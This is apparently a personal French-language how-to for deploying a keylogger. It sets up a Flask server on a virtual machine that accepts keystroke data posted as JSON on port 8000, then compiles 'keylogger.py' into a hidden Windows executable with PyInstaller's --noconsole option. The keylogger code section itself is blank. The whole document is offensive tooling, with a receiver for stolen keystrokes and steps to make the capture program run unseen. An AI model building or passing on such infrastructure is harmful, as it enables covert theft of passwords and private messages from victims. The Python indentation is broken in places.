#- preparation du serveur pour resevoir les fappe du clavier

	1- creer un machine virtuel
	2- installation de ssh dans ma machine virtuel
		sudo apt update
		sudo apt install openssh-server -y
	3- installer Python avec Flask
		sudo apt update
		sudo apt install python3-pip -y
		pip install flask
	4- Créez un fichier pour votre serveur
		nano server.py
	5- code python pour le seveur
		
		from flask import Flask, request

		app = Flask(__name__)


		@app.route("/", methods=["POST"])
	def receive_data():
  		# Récupère les données JSON envoyées par votre script
 		 data = request.json
  		print("\n[+] Données reçues avec succès !")
 		 print(f"Contenu : {data}")
  		return {"status": "success", "message": "Reçu !"}, 200


	if __name__ == "__main__":
 		 # 0.0.0.0 permet d'écouter sur le réseau local, port 8000
  		app.run(host="0.0.0.0", port=8000)

	6- lancer le sever 
		python3 server.py

#- realisation du code python
	1- 

	2- 
#- convertire le code python en fichier .exe (ça se fait sur windows)
	1- installation de PyInstaller
		pip install pyinstaller
	2- Se placer dans le dossier de votre script
	3- Générer le fichier .exe
		pyinstaller --onefile keylogger.py
		pyinstaller --onefile --noconsole keylogger.py
	4- retirer le fichier .exe dans le dossier qui se nomme dist

	NB: si la commande ne marcge pas, utiliser cette commande (python -m PyInstaller --onefile keylogger.py)
